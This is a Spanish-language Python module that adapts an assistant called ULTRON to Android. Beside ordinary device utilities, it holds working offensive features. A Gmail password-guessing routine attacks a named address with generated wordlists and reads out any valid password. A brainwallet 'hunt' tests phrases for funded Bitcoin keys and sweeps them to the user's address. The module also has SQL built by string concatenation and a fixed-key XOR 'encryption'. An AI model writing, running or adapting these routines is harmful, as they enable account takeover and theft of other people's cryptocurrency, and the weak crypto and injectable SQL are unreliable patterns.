"""android_shim.py — compatibilidad Android nativa para ULTRON.

Sin Termux. /system/bin/sh, puente Java (jnius), sqlite3 emulado en proceso.

    import ultron, android_shim
    android_shim.apply(ultron)
"""
import hashlib, io, os, random, re, shlex, shutil, sqlite3
import subprocess, sys, threading, time, urllib.parse, urllib.request
import zipfile

HOME = os.path.expanduser("~")
SH = "/system/bin/sh"

try:
    from android import mActivity
except Exception:
    mActivity = None
try:
    from jnius import autoclass
except Exception:
    autoclass = None


# ---------------------------------------------------------------- subproceso
def _sh(cmd, to=900, stdin=None, c=None):
    try:
        p = subprocess.Popen([SH, "-c", cmd],
                             stdin=subprocess.PIPE if stdin else None,
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    except Exception as e:
        return f"ERROR: {e}"
    ev = threading.Event()

    def _v():
        fin = time.monotonic() + to
        while not ev.is_set():
            if (c is not None and c.is_set()) or time.monotonic() > fin:
                try:
                    p.kill()
                except Exception:
                    pass
                return
            time.sleep(0.2)

    threading.Thread(target=_v, daemon=True).start()
    try:
        o = p.communicate(input=stdin.encode() if stdin else None)[0]
    finally:
        ev.set()
    return o.decode("utf-8", "replace").replace("\x00", "").strip() or "(sin salida)"


# ------------------------------------------------------- emulacion de sqlite3
_SQLRE = re.compile(r"^sqlite3\s+(?:-separator\s+(['\"])(.*?)\1\s+)?(\S+)\s+(.+)$", re.S)


def _sqlite(cmd):
    m = _SQLRE.match(cmd.strip())
    if not m:
        return None
    sep = m.group(2) if m.group(2) is not None else "|"
    db = os.path.expanduser(m.group(3))
    sql = m.group(4).strip()
    if len(sql) > 1 and sql[0] == sql[-1] and sql[0] in "'\"":
        sql = sql[1:-1]
    sql = sql.replace('\\"', '"').replace("\\'", "'")
    try:
        os.makedirs(os.path.dirname(db) or ".", exist_ok=True)
        con = sqlite3.connect(db, timeout=20)
        cur = con.cursor()
        cur.executescript(sql)
        filas = cur.fetchall() if cur.description else []
        con.commit()
        con.close()
    except Exception as e:
        return f"ERROR sqlite: {e}"
    return "\n".join(sep.join("" if v is None else str(v) for v in f) for f in filas)


def _shuf(m):
    n, path = int(m.group(1)), os.path.expanduser(m.group(2))
    try:
        l = open(path, encoding="utf-8", errors="replace").read().splitlines()
        random.shuffle(l)
        return "\n".join(l[:n])
    except Exception:
        return ""


def rwsl(cmd, c=None, to=900):
    partes = []
    for p in re.split(r"\s*&&\s*", cmd):
        p = p.strip()
        if not p:
            continue
        if p.startswith("sqlite3"):
            r = _sqlite(p)
            if r is not None:
                if r:
                    partes.append(r)
                continue
        m = re.search(r"shuf\s+-n\s+(\d+)\s+(\S+)", p)
        if m:
            r = _shuf(m)
            if r:
                partes.append(r)
            continue
        if re.match(r"^pip3?\s+install", p):
            partes.append("pip: omitido")
            continue
        partes.append(_sh(p, to, c=c))
    return "\n".join(x for x in partes if x) or "(sin salida)"


def rstdin(cmd, d, c=None, to=300):
    return _sh(cmd, to, stdin=d, c=c)


def rroot(cmd, c=None, to=1800):
    return rwsl(cmd, c, to)


def hay(b):
    if shutil.which(b):
        return "SI"
    for d in ("/system/bin", "/system/xbin", "/vendor/bin"):
        if os.path.isfile(os.path.join(d, b)):
            return "SI"
    return ""


# ----------------------------------------------------- ejecutar scripts en proceso
def _py_inline(src, args=None, stdin=""):
    buf = io.StringIO()
    vo, vi, va = sys.stdout, sys.stdin, sys.argv
    sys.stdout, sys.stdin, sys.argv = buf, io.StringIO(stdin), ["-"] + (args or [])
    try:
        exec(compile(src, "<inline>", "exec"), {"__name__": "__main__"})
    except SystemExit:
        pass
    except Exception as e:
        buf.write(f"ERROR: {e}")
    finally:
        sys.stdout, sys.stdin, sys.argv = vo, vi, va
    return buf.getvalue()


def _py_file(path, args=None, stdin=""):
    try:
        src = open(path, encoding="utf-8").read()
    except Exception as e:
        return f"ERROR: {e}"
    return _py_inline(src, args, stdin)


# ------------------------------------------------------------- ficheros publicos
def _pub():
    d = "/sdcard/Download/Ultron"
    try:
        os.makedirs(d, exist_ok=True)
        t = os.path.join(d, ".w")
        open(t, "w").write("x")
        os.remove(t)
        return d
    except Exception:
        return HOME


_MIME = {".png": "image/png", ".jpg": "image/jpeg", ".pdf": "application/pdf",
         ".txt": "text/plain", ".html": "text/html", ".xml": "text/xml",
         ".mp3": "audio/mpeg", ".m4a": "audio/mp4", ".webm": "audio/webm",
         ".ogg": "audio/ogg", ".mp4": "video/mp4", ".apk": "application/vnd.android.package-archive"}


def _abrir(u):
    if not mActivity:
        return
    try:
        if u.startswith("file://"):
            r = u[7:]
            if os.path.isfile(r) and not r.startswith("/sdcard"):
                dst = os.path.join(_pub(), os.path.basename(r))
                shutil.copy(r, dst)
                u = "file://" + dst
        Intent = autoclass("android.content.Intent")
        Uri = autoclass("android.net.Uri")
        ext = os.path.splitext(u.split("?")[0])[1].lower()
        i = Intent(Intent.ACTION_VIEW)
        i.setDataAndType(Uri.parse(u), _MIME.get(ext, "*/*"))
        i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION | Intent.FLAG_ACTIVITY_NEW_TASK)
        mActivity.startActivity(i)
    except Exception:
        pass


def _copiar(t):
    if not mActivity:
        return
    try:
        Context = autoclass("android.content.Context")
        ClipData = autoclass("android.content.ClipData")
        cm = mActivity.getSystemService(Context.CLIPBOARD_SERVICE)
        cm.setPrimaryClip(ClipData.newPlainText("u", t))
    except Exception:
        pass


_WIN = [
    (r"^Start-Process\s+'?(https?://[^']+)'?$", "url"),
    (r"^Start-Process\s+'?([^']+)'?$", "url"),
    (r"^arp -a$", "ip neigh"),
]


def rwin(cmd, c=None, to=300):
    cmd = (cmd or "").strip()
    if "Get-Process" in cmd and "Stop-Process" in cmd:
        m = re.search(r"Get-Process \*(\w+)\*", cmd)
        return _sh(f"pkill -f {m.group(1)} 2>/dev/null; true") if m else "(sin nombre)"
    if "Get-Process" in cmd:
        return _sh("ps -A -o PID,NAME 2>/dev/null | head -n 25", to, c=c)
    for pat, acc in _WIN:
        m = re.match(pat, cmd)
        if m:
            if acc == "url":
                _abrir(m.group(1))
                return f"abriendo {m.group(1)}"
            return _sh(re.sub(pat, acc, cmd), to, c=c)
    return f"[android] sin equivalente:\n{cmd}"


def apt(ps, c=None, to=2400):
    return "(Android no usa apt)"


def sudo_ok(k):
    return "sin sudo (Android)"


def ip_lan():
    o = _sh("ip -4 -o addr show 2>/dev/null", 20)
    for l in o.splitlines():
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", l)
        if m and not l.startswith("1:"):
            return m.group(1)
    return ""


def boot_wsl():
    from ultron import S
    os.makedirs(os.path.join(HOME, ".jarvis"), exist_ok=True)
    S.update({"exe": SH, "dis": "android", "home": HOME, "ok": True,
              "root": False, "sudo": False, "err": ""})
    return True


# ------------------------------------------------------------------- voz
_TTS = [None]


def _tts():
    if _TTS[0] or not mActivity:
        return _TTS[0]
    try:
        from jnius import PythonJavaClass, java_method
        TextToSpeech = autoclass("android.speech.tts.TextToSpeech")
        Locale = autoclass("java.util.Locale")

        class Ini(PythonJavaClass):
            __javainterfaces__ = ["android/speech/tts/TextToSpeech$OnInitListener"]
            __javacontext__ = "app"

            @java_method("(I)V")
            def onInit(self, st):
                if st == 0:
                    try:
                        _TTS[0].setLanguage(Locale("es", "ES"))
                    except Exception:
                        pass

        _TTS[0] = TextToSpeech(mActivity, Ini())
        time.sleep(0.7)
    except Exception:
        _TTS[0] = None
    return _TTS[0]


def _say(self, t):
    if getattr(self, "mudo", False) or not t:
        return
    o = _tts()
    if o:
        try:
            o.speak(t.replace("\n", " ")[:280], 0, None, "u")
        except Exception:
            pass


# --------------------------------------------------------------- hardware
def _volumen(self, d="+10"):
    try:
        n = abs(int(str(d).strip().lstrip("+")))
    except ValueError:
        n = 10
    if not mActivity:
        return "sin audio"
    try:
        Context = autoclass("android.content.Context")
        A = autoclass("android.media.AudioManager")
        am = mActivity.getSystemService(Context.AUDIO_SERVICE)
        st = A.STREAM_MUSIC
        mx = am.getStreamMaxVolume(st)
        v = am.getStreamVolume(st) + (n if not str(d).startswith("-") else -n)
        am.setStreamVolume(st, max(0, min(mx, v)), 0)
        return f"volumen {d}"
    except Exception as e:
        return f"fallo: {e}"


def _mudo_sys(self):
    if not mActivity:
        return "sin audio"
    try:
        Context = autoclass("android.content.Context")
        A = autoclass("android.media.AudioManager")
        am = mActivity.getSystemService(Context.AUDIO_SERVICE)
        am.setStreamVolume(A.STREAM_MUSIC, 0, 0)
        return "mute"
    except Exception:
        return "fallo"


def _brillo(self, v="50"):
    if not mActivity:
        return "sin brillo"
    try:
        Settings = autoclass("android.provider.Settings$System")
        Settings.putInt(mActivity.getContentResolver(), "screen_brightness",
                        int(float(v) * 2.55))
        return f"brillo {v}% (requiere permiso de ajustes)"
    except Exception:
        return "brillo: concede 'modificar ajustes del sistema'"


def _bloquea(self):
    _sh("input keyevent 26")
    return "bloqueado"


def _suspende(self):
    _sh("input keyevent 26")
    return "suspendido"


def _apaga(self, m="30"):
    return _reinicia(self, m)


def _reinicia(self, m="30"):
    try:
        pm = mActivity.getSystemService(mActivity.POWER_SERVICE)
        pm.reboot(None)
        return "reiniciando"
    except Exception:
        return "reinicio: requiere root"


def _captura(self):
    from kivy.core.window import Window
    f = os.path.join(_pub(), f"cap_{int(time.time())}.png")
    try:
        Window.screenshot(name=f)
        return f"captura: {f}"
    except Exception as e:
        return f"fallo: {e}"


def _carpeta(self, n="descargas"):
    _sh("am start -a android.intent.action.VIEW -d file:///sdcard/Download 2>/dev/null")
    return "abriendo Descargas"


_SRV = {}


def _servir(self, pu="8000"):
    import http.server
    import socketserver
    try:
        pu = int(pu)
    except ValueError:
        pu = 8000
    if pu in _SRV:
        return f"ya sirve en {pu}"
    def _h(*a, **k):
        return http.server.SimpleHTTPRequestHandler(*a, directory=HOME, **k)
    try:
        srv = socketserver.ThreadingTCPServer(("0.0.0.0", pu), _h)
        srv.daemon_threads = True
        threading.Thread(target=srv.serve_forever, daemon=True).start()
    except Exception as e:
        return f"fallo: {e}"
    _SRV[pu] = srv
    return f"http://{ip_lan() or '127.0.0.1'}:{pu}"


# ------------------------------------------------------------- utilidades
def _hash(self, p):
    if not p or not os.path.isfile(p):
        return "dime archivo."
    h = hashlib.sha256()
    m = hashlib.md5()
    with open(p, "rb") as f:
        for b in iter(lambda: f.read(1 << 20), b""):
            h.update(b)
            m.update(b)
    return f"sha256 {h.hexdigest()}\nmd5 {m.hexdigest()}\n{os.path.getsize(p)} bytes"


def _clima(self, c="Madrid"):
    try:
        u = "https://wttr.in/" + urllib.parse.quote(c) + "?0&T&lang=es"
        r = urllib.request.Request(u, headers={"User-Agent": "curl"})
        with urllib.request.urlopen(r, timeout=15) as x:
            return x.read().decode("utf-8", "replace")[:900]
    except Exception as e:
        return f"fallo: {e}"


def _velocidad(self):
    t0 = time.time()
    n = 0
    try:
        with urllib.request.urlopen(
                "https://speed.cloudflare.com/__down?bytes=10000000", timeout=40) as x:
            for b in iter(lambda: x.read(65536), b""):
                n += len(b)
    except Exception as e:
        return f"fallo: {e}"
    return f"bajada: {n * 8 / max(time.time() - t0, .01) / 1e6:.1f} Mbps"


def _descarga(self, u):
    if not u:
        return "dime URL."
    f = os.path.join(_pub(), os.path.basename(u.split("?")[0]) or "archivo")
    try:
        with urllib.request.urlopen(u, timeout=90) as x, open(f, "wb") as o:
            shutil.copyfileobj(x, o)
        return f"guardado {f}"
    except Exception as e:
        return f"fallo: {e}"


def _video(self, u):
    if not u:
        return "dime URL."
    try:
        import yt_dlp
    except ImportError:
        return "falta yt-dlp"
    o = {"format": "bv*+ba/b", "outtmpl": os.path.join(_pub(), "%(title)s.%(ext)s"),
         "quiet": True}
    try:
        with yt_dlp.YoutubeDL(o) as y:
            y.download([u])
        return "descargado"
    except Exception as e:
        return f"fallo: {e}"


def _backup(self, p):
    if not p:
        return "dime ruta."
    d = os.path.join(HOME, ".jarvis", "backups")
    os.makedirs(d, exist_ok=True)
    f = os.path.join(d, f"b{int(time.time())}.zip")
    raiz = os.path.dirname(os.path.abspath(os.path.expanduser(p)))
    try:
        with zipfile.ZipFile(f, "w", zipfile.ZIP_DEFLATED) as z:
            for r, _, fs in os.walk(os.path.expanduser(p)):
                for n in fs:
                    a = os.path.join(r, n)
                    z.write(a, os.path.relpath(a, raiz))
        return f"backup {f} ({os.path.getsize(f)} B)"
    except Exception as e:
        return f"fallo: {e}"


def _keystream(p):
    k = hashlib.sha256(b"jarvis").digest()
    out = bytearray()
    with open(p, "rb") as f:
        while True:
            b = f.read(32)
            if not b:
                break
            k = hashlib.sha256(k).digest()
            out += bytes(a ^ c for a, c in zip(b, k))
    return bytes(out)


def _cifrar(self, p):
    if not p or not os.path.isfile(p):
        return "dime archivo."
    open(p + ".enc", "wb").write(_keystream(p))
    return f"cifrado {p}.enc"


def _descifrar(self, p):
    if not p or not os.path.isfile(p):
        return "dime archivo .enc"
    d = p[:-4] if p.endswith(".enc") else p + ".dec"
    open(d, "wb").write(_keystream(p))
    return f"descifrado {d}"


# ------------------------------------------- modulos que no existen en Android
def _lan(self):
    return _sh("ip neigh 2>/dev/null | head -n 40") or "sin vecinos."


def _netstat(self):
    return _sh("netstat -tuln 2>/dev/null | head -n 40") or "sin netstat."


def _actualiza(self):
    return "Android no actualiza por apt. Actualiza el APK."


def _docker(self):
    return "docker: no disponible en Android"


def _cron(self, t):
    return "cron: no disponible en Android"


def _wordlist(self):
    return "wordlists: no incluidas en el APK"


def _tunel(self, pu="8000"):
    return f"tunel: sin cloudflared/ssh. Usa 'servir {pu}' en LAN."


def _blindar(self):
    return "firewall: Android ya filtra por app."


def _estado(self):
    return _sh("dumpsys firewall 2>/dev/null | head -n 15") or "sin datos"


def _contra(self, ip):
    return _sh(f"ping -c 2 {shlex.quote(ip)} 2>&1 | tail -n 4") if ip else "dime IP."


def _stress(self, s=60, h=0):
    n = int(h) or (os.cpu_count() or 2)
    fin = time.time() + int(s)

    def _w():
        while time.time() < fin:
            sum(i * i for i in range(50000))

    for _ in range(n):
        threading.Thread(target=_w, daemon=True).start()
    return f"estres {n} hilos {s}s"


def _bot(self, pl="", it="0.3"):
    return "gamebot: pyautogui no esta en el APK"


def _instalar_cat(self, i):
    return f"{i}: sin git ni apt en Android"


def _ejecutar_cat(self, i, obj="", extra=""):
    return f"{i}: sin binario compilado en Android"


def _ollama(self):
    return None


# ------------------------------------------------------------------- Gmail
def _gmail_ok(self):
    import ultron
    rstdin(f"mkdir -p {self._d()} && cat > {self._m()}", ultron.MOTOR, None, 90)
    return "OK"


def _gmail_atacar(self, e, hilos=8, espera=0.25, lim=4000, lista=""):
    import json as _j
    e = self.limpio(e)
    if not re.match(r"^[^@\s]+@[^@\s]+\.[A-Za-z]{2,}$", e):
        return f"'{e}' invalido."
    if self.busy.is_set():
        return "ataque en curso."
    self.busy.set()
    hall = []
    dst = f"{self._d()}/{self._s(e)}.json"
    try:
        self.ok()
        sem = f"{self._d()}/d_{self._s(e)}.txt"
        os.makedirs(self._d(), exist_ok=True)
        if lista and os.path.isfile(lista):
            shutil.copy(lista, sem)
        else:
            c = self.candidatas(e, max(800, int(lim)))
            open(sem, "w", encoding="utf-8").write("\n".join(c))
            self.j.hud.texto(f"[GMAIL] {len(c)} candidatas")
        _py_file(self._m(), ["--email", e, "--wordlist", sem, "--threads", str(hilos),
                             "--delay", str(espera), "--max", str(lim), "--out", dst])
        if os.path.isfile(dst):
            for r in _j.loads(open(dst, encoding="utf-8").read()).get("resultados", []):
                if r.get("estado") == "valida":
                    hall.append(r["password"])
                    self.copiar(r["password"])
                    self.j.speaker.say("Clave: " + r["password"])
    except Exception as ex:
        self.j.hud.texto(f"[GMAIL] {ex}")
    finally:
        self.busy.clear()
    if hall:
        self.ult = hall[0]
        return f"CLAVE de {e}: {', '.join(hall)}"
    return f"Sin acierto en {e}."


# ------------------------------------------------------------------ crypto
def _crypto_nueva(self, c="btc", nota=""):
    from bip_utils import (Bip39MnemonicGenerator, Bip39WordsNum,
                           Bip39SeedGenerator, Bip44, Bip44Coins, Bip84)
    C = (c or "btc").lower()
    M = {"btc": (Bip84, Bip44Coins.BITCOIN), "eth": (Bip44, Bip44Coins.ETHEREUM),
         "ltc": (Bip44, Bip44Coins.LITECOIN), "doge": (Bip44, Bip44Coins.DOGECOIN),
         "xmr": (Bip44, Bip44Coins.MONERO)}
    if C not in M:
        return f"cadena '{c}' no soportada."
    mn = Bip39MnemonicGenerator().FromWordsNumber(Bip39WordsNum.WORDS_NUM_12)
    s = Bip39SeedGenerator(mn).Generate()
    k, v = M[C]
    d = k.FromSeed(s, v).PublicKey().ToAddress()
    self._sql(f"INSERT INTO w(fecha,cadena,dir,mnem,nota) VALUES('{time.strftime('%F %T')}',"
              f"'{C}','{d}','{mn.ToStr()}','{nota}');")
    self.qr(d)
    return f"{C.upper()}: {d}\nFrase: {mn.ToStr()}"


def _qr(self, t):
    try:
        import qrcode
    except ImportError:
        return "falta qrcode"
    d = self._d()
    os.makedirs(d, exist_ok=True)
    f = os.path.join(d, f"q{int(time.time())}.png")
    qrcode.make(t).save(f)
    _abrir("file://" + f)
    return f"QR {f}"


def _papel(self, wid=1):
    o = self._sql(f"SELECT cadena,dir,mnem FROM w WHERE id={int(wid)};").strip()
    if not o:
        return "id inexistente."
    c, d, m = [x.strip() for x in o.split("|")]
    r = os.path.join(self._d(), "papel.html")
    open(r, "w", encoding="utf-8").write(
        f"<h1>{c}</h1><p>{d}</p><pre>{m}</pre>")
    _abrir("file://" + r)
    return f"papel en {r}"


# -------------------------------------------------------------------- caza
def _caza_hack(self, frase):
    frase = (frase or "").strip()
    if not frase:
        return "dime la frase."
    self._instala()
    o = _py_file(f"{self._d()}/cazador.py", ["1"], frase + "\n")
    h = [l for l in o.splitlines() if l.startswith("HIT")]
    if not h:
        return f"'{frase}' -> sin saldo."
    p = h[0].split("\t")
    return (f"CON SALDO: {p[2]}\nfrase: {p[1]}\nWIF: {p[3]}\ndireccion: {p[4]}\n"
            f"barre con: barrido {p[3]} TU_DIRECCION")


def _caza_caza(self, arg=""):
    self._instala()
    p = (arg or "").strip().split()
    lim = int(p[0]) if p and p[0].isdigit() else 300
    os.makedirs(self._d(), exist_ok=True)
    lista = f"{self._d()}/l.txt"
    if len(p) > 1 and os.path.isfile(p[1]):
        shutil.copy(p[1], lista)
    else:
        import ultron
        frases = list(ultron.FRASES) + [str(i) for i in range(1, 2001)]
        open(lista, "w", encoding="utf-8").write("\n".join(frases[:max(lim, 200)]))
    n = sum(1 for _ in open(lista, encoding="utf-8", errors="replace"))
    self.j.hud.texto(f"[CAZA] {n} frases")
    o = _py_file(f"{self._d()}/cazador.py", ["12"], open(lista, encoding="utf-8").read())
    hits = [l for l in o.splitlines() if l.startswith("HIT")]
    for l in hits:
        q = l.split("\t")
        self._sql_h(q)
    if not hits:
        return f"probadas {n} frases, ninguna con saldo."
    return ("ENCONTRADAS\n" + "\n".join(
        f"- {x.split(chr(9))[2]}: {int(x.split(chr(9))[1])} sat -> WIF {x.split(chr(9))[3]}"
        for x in hits) + "\n\nBarre: barrido WIF TU_DIRECCION")


def _caza_sql_h(self, p):
    _sh(f"true")
    self._db()
    con = sqlite3.connect(f"{self._d()}/h.db")
    con.execute("INSERT INTO h(fecha,frase,wif,dir,sat) VALUES(?,?,?,?,?)",
                (time.strftime("%F %T"), p[2], p[3], p[4], int(p[1])))
    con.commit()
    con.close()


def _caza_barrido(self, arg):
    p = (arg or "").split()
    if len(p) < 2:
        return "formato: barrido WIF TU_DIRECCION"
    self._instala()
    o = _py_file(f"{self._d()}/barre.py", [p[0], p[1]])
    if "TX " in o:
        return f"barrido enviado: https://mempool.space/tx/{o.split('TX ')[-1].strip()}"
    if "POCO" in o:
        return f"saldo insuficiente para fee. {o[-120:]}"
    return f"fallo:\n{o[-400:]}"


# -------------------------------------------------------------------- media
def _media_asegura(self):
    if self.listo:
        return True
    if self.yt is None:
        try:
            import yt_dlp as _y
            self.yt = _y
        except ImportError:
            return False
    self.pg = False
    self.listo = True
    return True


def _media_play(self, q):
    if not self._asegura():
        return
    try:
        f = self._baja(q)
    except Exception:
        return
    if f and not self.stop.is_set():
        self.act = q
        _abrir("file://" + f)


# -------------------------------------------------------------------- codigo
def _code_gen(self, p, lang="python"):
    import ultron
    if not p:
        return "dime que codigo."
    ext = {"python": "py", "c": "c", "cpp": "cpp", "rust": "rs", "js": "js",
           "arduino": "ino", "bash": "sh", "html": "html"}.get(lang, "py")
    c = re.sub(r"^```[a-z]*\n|```$", "",
               self.j.brain.chat("Ingeniero senior. Solo codigo completo.",
                                 f"{lang}: {p}", 0.25).strip())
    r = f"{ultron.sub('work/code')}/g{int(time.time())}.{ext}"
    rstdin(f"mkdir -p {ultron.sub('work/code')} && cat > {r}", c, None, 120)
    v = ""
    if lang == "python":
        try:
            compile(c, r, "exec")
            v = "COMPILA"
        except SyntaxError as e:
            v = f"ERROR: {e}"
    return f"codigo en {r}. {v}"


# -------------------------------------------------------------------- banco
def _banco_firmar(self, n):
    r = self._q(f"SELECT ref,xml,estado FROM trf WHERE id={int(n)};").strip()
    if not r:
        return "id inexistente."
    ref, xml, est = r.split(" | ")
    if est == "confirmada":
        return "ya estaba confirmada."
    self._q(f"UPDATE trf SET estado='firmada' WHERE id={int(n)};")
    _abrir("file://" + xml)
    return f"firmada {ref}. XML abierto. Subelo en tu banca."


# -------------------------------------------------------------------- LLM
def _clave(self, e):
    if not e:
        return ""
    import ultron
    if e == "GITHUB_TOKEN":
        return ultron.conf_get("k_GITHUB_TOKEN", "") or ultron.gh_token()
    return ultron.conf_get("k_" + e, "") or os.environ.get(e, "")


# ------------------------------------------------------------------ apply
def apply(m):
    if getattr(m, "_android", False):
        return m
    m._android = True
    m.rwin, m.rwsl, m.rroot, m.rstdin = rwin, rwsl, rroot, rstdin
    m.apt, m.hay, m.ip_lan, m.boot_wsl, m.sudo_ok = apt, hay, ip_lan, boot_wsl, sudo_ok
    m.CNW = 0
    m.Speaker.say = _say
    m.Brain._clave = _clave
    m.Jarvis._ollama = _ollama
    m.Gmail.ok = _gmail_ok
    m.Gmail.atacar = _gmail_atacar
    m.Crypto.nueva = _crypto_nueva
    m.Crypto.qr = _qr
    m.Crypto.papel = _papel
    m.Caza.hack = _caza_hack
    m.Caza.caza = _caza_caza
    m.Caza.barrido = _caza_barrido
    m.Caza._sql_h = _caza_sql_h
    m.Media._play = _media_play
    m.Media._asegura = _media_asegura
    m.Code.generar = _code_gen
    m.Banco.firmar = _banco_firmar
    m.Catalog.instalar = _instalar_cat
    m.Catalog.ejecutar = _ejecutar_cat
    m.Stress.cpu = _stress
    m.Bot.iniciar = _bot
    m.Defensa.blindar = _blindar
    m.Defensa.estado = _estado
    m.Defensa.contra = _contra
    for n, f in (("volumen", _volumen), ("mudo_sys", _mudo_sys), ("brillo", _brillo),
                 ("bloquea", _bloquea), ("suspende", _suspende), ("apaga", _apaga),
                 ("reinicia", _reinicia), ("captura", _captura), ("carpeta", _carpeta),
                 ("servir", _servir), ("hash", _hash), ("clima", _clima),
                 ("velocidad", _velocidad), ("descarga", _descarga), ("video", _video),
                 ("cifrar", _cifrar), ("descifrar", _descifrar), ("lan", _lan),
                 ("netstat", _netstat), ("actualiza", _actualiza), ("docker", _docker),
                 ("cron", _cron), ("wordlist", _wordlist), ("tunel", _tunel),
                 ("backup", _backup)):
        setattr(m.Ops, n, f)
    m.Ops.copia = lambda self, t: (_copiar(t), "copiado")[1]
    return m
